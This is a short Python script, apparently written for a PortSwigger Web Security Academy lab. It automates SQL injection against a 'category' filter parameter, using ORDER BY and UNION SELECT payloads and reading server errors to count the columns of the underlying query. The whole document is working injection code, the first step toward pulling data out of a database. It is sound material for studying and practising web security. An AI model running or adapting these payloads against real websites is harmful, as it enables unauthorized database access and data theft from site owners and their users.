"""
This script determines the number of columns in a SQL query by using both the ORDER BY and UNION SELECT techniques.
"""
import requests

# * Using UNION SELECT to determine the number of columns
def get_columns_union():
    cols=1
    while True:
        payload = f"' UNION SELECT null{', null'*(cols-1)} -- "
        response = session.get(url + 'filter?category=' + payload)
        if 'Internal Server Error' not in response.text:
            print(f"Number of columns: {cols}")
            break
        cols += 1

# * Using ORDER BY to determine the number of columns
def get_columns_order_by():
    cols=1
    while True:
        payload = f"' ORDER BY {cols} -- "
        response = session.get(url + 'filter?category=' + payload)
        if 'Internal Server Error' in response.text:
            print(f"Number of columns: {cols-1}")
            break
        cols += 1

session = requests.session()
url = 'https://0a0a00ab03af39d5830582ee00f6001d.web-security-academy.net/'

get_columns_order_by()
get_columns_union()